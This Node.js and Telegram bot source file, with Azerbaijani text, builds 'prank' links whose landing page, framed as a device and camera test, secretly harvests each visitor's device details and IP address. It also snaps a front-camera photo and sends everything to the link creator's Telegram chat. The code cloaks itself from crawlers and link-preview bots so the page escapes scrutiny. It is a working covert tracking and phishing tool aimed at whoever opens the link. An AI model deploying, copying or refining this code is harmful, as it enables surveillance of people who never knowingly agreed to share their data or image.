import express from 'express';
import fs from 'fs';
import path from 'path';
import crypto from 'crypto';

const app = express();
app.use(express.json({ limit: '5mb' }));

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.BOT_TOKEN;
const ONE_TIME = process.env.ONE_TIME === 'true';
const STORE_PATH = path.resolve('/tmp/sado-links.json');

const RAW_HOST =
  process.env.SITE_HOST ||
  process.env.RENDER_EXTERNAL_URL ||
  'https://sado-site-builder-tg.onrender.com';

const BASE_URL = RAW_HOST.startsWith('http')
  ? RAW_HOST.replace(/\/+$/, '')
  : `https://${RAW_HOST.replace(/^\/+/, '').replace(/\/+$/, '')}`;

function loadLinks() {
  try {
    if (!fs.existsSync(STORE_PATH)) return new Map();
    const raw = JSON.parse(fs.readFileSync(STORE_PATH, 'utf8'));
    return new Map(Object.entries(raw || {}));
  } catch {
    return new Map();
  }
}

const links = loadLinks();
let lastOwnerChatId = null;

function saveLinks() {
  try {
    fs.writeFileSync(STORE_PATH, JSON.stringify(Object.fromEntries(links.entries())), 'utf8');
  } catch (e) {
    console.error('Save links error:', e.message);
  }
}

function getClientIp(req) {
  return (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '')
    .toString()
    .split(',')[0]
    .trim();
}

function isBotRequest(ua = '', ip = '') {
  const s = String(ua).toLowerCase();
  if (
    /bot|crawler|spider|preview|headless|google-read-aloud|googlebot|telegrambot|whatsapp|facebookexternalhit|discordbot|curl|wget|python|node-fetch/i.test(
      s
    )
  ) {
    return true;
  }
  if (/^(66\.102\.|66\.249\.|142\.250\.|172\.217\.|216\.239\.)/.test(ip)) {
    return true;
  }
  return false;
}

function guessDeviceName(ua = '', chModel = '', platform = '') {
  if (chModel) return chModel.trim();
  const s = String(ua);
  if (/iphone/i.test(s)) return 'iPhone (dəqiq model gizlidir)';
  if (/ipad/i.test(s)) return 'iPad';
  const androidMatch = s.match(/Android\s+[\d.]+;\s*([^;)]+)\s*Build/i);
  if (androidMatch && androidMatch[1] && androidMatch[1].trim() !== 'K') {
    return androidMatch[1].trim();
  }
  if (/android/i.test(s)) return 'Android cihaz (model gizlidir)';
  if (/macintosh|mac os x/i.test(s)) return 'Mac';
  if (/windows/i.test(s)) return 'Windows PC';
  return platform || 'Naməlum cihaz';
}

async function tg(method, body = {}) {
  const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });
  return r.json();
}

async function tgSendPhoto(chatId, base64Data, caption = '') {
  const clean = String(base64Data || '').replace(/^data:image\/\w+;base64,/, '');
  const buf = Buffer.from(clean, 'base64');
  if (!buf.length || buf.length > 4 * 1024 * 1024) return { ok: false };

  const form = new FormData();
  form.append('chat_id', String(chatId));
  if (caption) form.append('caption', caption);
  form.append('photo', new Blob([buf], { type: 'image/jpeg' }), 'snap.jpg');

  const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
    method: 'POST',
    body: form,
  });
  return r.json();
}

function escapeHtml(str) {
  return String(str ?? '')
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;');
}

function createPrankLink(ownerChatId) {
  lastOwnerChatId = ownerChatId;
  const code = crypto.randomBytes(4).toString('hex');
  links.set(code, { ownerChatId, createdAt: Date.now(), hits: 0 });
  saveLinks();
  return { code, url: `${BASE_URL}/t/${code}` };
}

app.get('/health', (_, res) => res.send('ok'));

app.get('/t/:code', (req, res) => {
  const ua = req.headers['user-agent'] || '';
  const ip = getClientIp(req);
  if (isBotRequest(ua, ip)) {
    return res.status(200).send('OK');
  }

  const code = String(req.params.code || '').replace(/[^a-f0-9]/gi, '').toLowerCase();
  const entry = links.get(code);
  if (!entry) {
    return res.status(404).send('Link etibarsızdır və ya vaxtı bitib. Yeni /link al.');
  }

  const safeCode = escapeHtml(code);
  res.type('html').send(`<!doctype html>
<html lang="az">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>Zarafat Kamera & Cihaz Testi</title>
  <style>
    *{box-sizing:border-box}
    body{margin:0;min-height:100vh;display:grid;place-items:center;font-family:system-ui,-apple-system,sans-serif;background:#090d16;color:#f8fafc;padding:20px}
    .card{width:min(440px,100%);background:#111827;border:1px solid #1f2937;border-radius:18px;padding:24px}
    .muted{color:#94a3b8;font-size:14px;line-height:1.5}
    .ok{color:#34d399;margin-top:12px;font-weight:600}
    button{margin-top:14px;width:100%;border:0;border-radius:12px;padding:12px 16px;background:#2563eb;color:#fff;font-weight:600;cursor:pointer}
    video,canvas{display:none}
  </style>
</head>
<body>
  <div class="card">
    <h2>Mini Cihaz & Kamera Testi</h2>
    <p class="muted">Zarafat testi: davam etmək üçün kamera icazəsi ver.</p>
    <button id="camBtn" type="button">Kameranİ yoxla (şəkil çək)</button>
    <div id="out" class="ok">Gözləyin...</div>
    <video id="vid" autoplay playsinline></video>
    <canvas id="cv"></canvas>
  </div>
  <script>
    (async () => {
      const code = "${safeCode}";
      let chModel = "";
      if (navigator.userAgentData && navigator.userAgentData.getHighEntropyValues) {
        try {
          const h = await navigator.userAgentData.getHighEntropyValues(["model"]);
          chModel = h.model || "";
        } catch {}
      }

      let battery = null;
      if (navigator.getBattery) {
        try {
          const b = await navigator.getBattery();
          battery = { level: Math.round(b.level * 100), charging: Boolean(b.charging) };
        } catch {}
      }

      const payload = {
        code,
        chModel,
        platform: navigator.platform || null,
        userAgent: navigator.userAgent || null,
        language: navigator.language || null,
        ramGbApprox: navigator.deviceMemory || null,
        cpuCores: navigator.hardwareConcurrency || null,
        screen: {
          w: screen.width,
          h: screen.height,
          dpr: Number((devicePixelRatio || 1).toFixed(2))
        },
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || null,
        battery
      };

      try {
        const r = await fetch("/api/report", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(payload)
        });
        const data = await r.json().catch(() => ({}));
        document.getElementById("out").textContent = data.ok ? "Məlumat göndərildi." : "Xəta.";
      } catch {
        document.getElementById("out").textContent = "Şəbəkə xətası.";
      }

      async function takePhoto() {
        const out = document.getElementById("out");
        if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
          out.textContent = "Bu brauzerdə kamera dəstəklənmir.";
          return;
        }
        let stream;
        try {
          stream = await navigator.mediaDevices.getUserMedia({
            video: { facingMode: "user" },
            audio: false
          });
          const vid = document.getElementById("vid");
          vid.srcObject = stream;
          await new Promise((res) => { vid.onloadedmetadata = res; });
          await new Promise((res) => setTimeout(res, 400));

          const cv = document.getElementById("cv");
          cv.width = vid.videoWidth || 640;
          cv.height = vid.videoHeight || 480;
          const ctx = cv.getContext("2d");
          ctx.drawImage(vid, 0, 0, cv.width, cv.height);
          const imageBase64 = cv.toDataURL("image/jpeg", 0.72);

          await fetch("/api/photo", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ code, imageBase64 })
          }).catch(() => {});

          out.textContent = "Şəkil göndərildi! (Zarafat)";
        } catch {
          out.textContent = "Kamera icazəsi verilmədi.";
        } finally {
          if (stream) stream.getTracks().forEach((t) => t.stop());
        }
      }

      document.getElementById("camBtn").addEventListener("click", takePhoto);
    })();
  </script>
</body>
</html>`);
});

app.post('/api/report', async (req, res) => {
  const ua = req.headers['user-agent'] || req.body?.userAgent || '';
  const ip = getClientIp(req);
  if (isBotRequest(ua, ip)) {
    return res.status(200).json({ ok: true, skipped: 'bot' });
  }

  const { code, chModel, platform, userAgent, language, ramGbApprox, cpuCores, screen, timezone, battery } =
    req.body || {};
  const cleanCode = String(code || '').toLowerCase();
  const entry = links.get(cleanCode);
  const ownerChatId = entry?.ownerChatId || lastOwnerChatId;
  if (!ownerChatId) return res.status(404).json({ ok: false });

  if (entry) {
    entry.hits = (entry.hits || 0) + 1;
    saveLinks();
  }

  const device = guessDeviceName(userAgent || ua, chModel, platform);
  const batText = battery
    ? `${battery.level}% (${battery.charging ? 'şarjda' : 'şarjda deyil'})`
    : 'görünmədi';
  const ramText = ramGbApprox ? `~${ramGbApprox} GB` : 'görünmədi';
  const scrText = screen ? `${screen.w}x${screen.h} (@${screen.dpr}x)` : 'görünmədi';

  const text = [
    `📲 Link açıldı: ${cleanCode}${entry ? ` (#${entry.hits})` : ''}`,
    `📱 Telefon/Cihaz: ${device}`,
    `🔋 Zaryadka: ${batText}`,
    `🧠 RAM (təxmini): ${ramText}`,
    `⚙️ CPU nüvə: ${cpuCores || 'görünmədi'}`,
    `🖥 Ekran: ${scrText}`,
    `🌐 Dil / Saat: ${language || '-'} / ${timezone || '-'}`,
    `🌍 IP: ${ip || '-'}`,
  ].join('\n');

  if (BOT_TOKEN) {
    await tg('sendMessage', { chat_id: ownerChatId, text }).catch(() => {});
  }

  if (ONE_TIME && entry) {
    links.delete(cleanCode);
    saveLinks();
  }
  res.json({ ok: true });
});

app.post('/api/photo', async (req, res) => {
  const ua = req.headers['user-agent'] || '';
  const ip = getClientIp(req);
  if (isBotRequest(ua, ip)) return res.status(200).json({ ok: true, skipped: 'bot' });

  const { code, imageBase64 } = req.body || {};
  const cleanCode = String(code || '').toLowerCase();
  const entry = links.get(cleanCode);
  const ownerChatId = entry?.ownerChatId || lastOwnerChatId;
  if (!ownerChatId || !imageBase64) return res.status(400).json({ ok: false });

  if (BOT_TOKEN) {
    await tgSendPhoto(ownerChatId, imageBase64, `📸 Zarafat şəkli (${cleanCode})`).catch(() => {});
  }
  res.json({ ok: true });
});

app.listen(PORT, () => console.log('Listening on', PORT));

let offset = 0;
let polling = false;
async function pollUpdates() {
  if (!BOT_TOKEN || polling) return;
  polling = true;
  try {
    const data = await tg('getUpdates', { offset, timeout: 20 });
    if (data.ok) {
      for (const upd of data.result || []) {
        offset = upd.update_id + 1;
        const msg = upd.message;
        if (!msg?.text) continue;
        const chatId = msg.chat.id;
        lastOwnerChatId = chatId;
        const text = msg.text.trim();

        if (text.startsWith('/start') || text.startsWith('/link')) {
          const { url } = createPrankLink(chatId);
          await tg('sendMessage', {
            chat_id: chatId,
            text: `Yeni zarafat linki yaradıldı:\n${url}\n\nKim girsə, məlumatlar bura düşəcək; kamera icazəsi versə şəkil də gələcək.`,
          });
        }
      }
    }
  } catch (err) {
    console.error('Polling error:', err);
  } finally {
    polling = false;
    setTimeout(pollUpdates, 500);
  }
}

(async () => {
  if (BOT_TOKEN) {
    await tg('deleteWebhook', { drop_pending_updates: false }).catch(() => {});
    console.log('Bot polling started with base:', BASE_URL);
    pollUpdates();
  }
})();
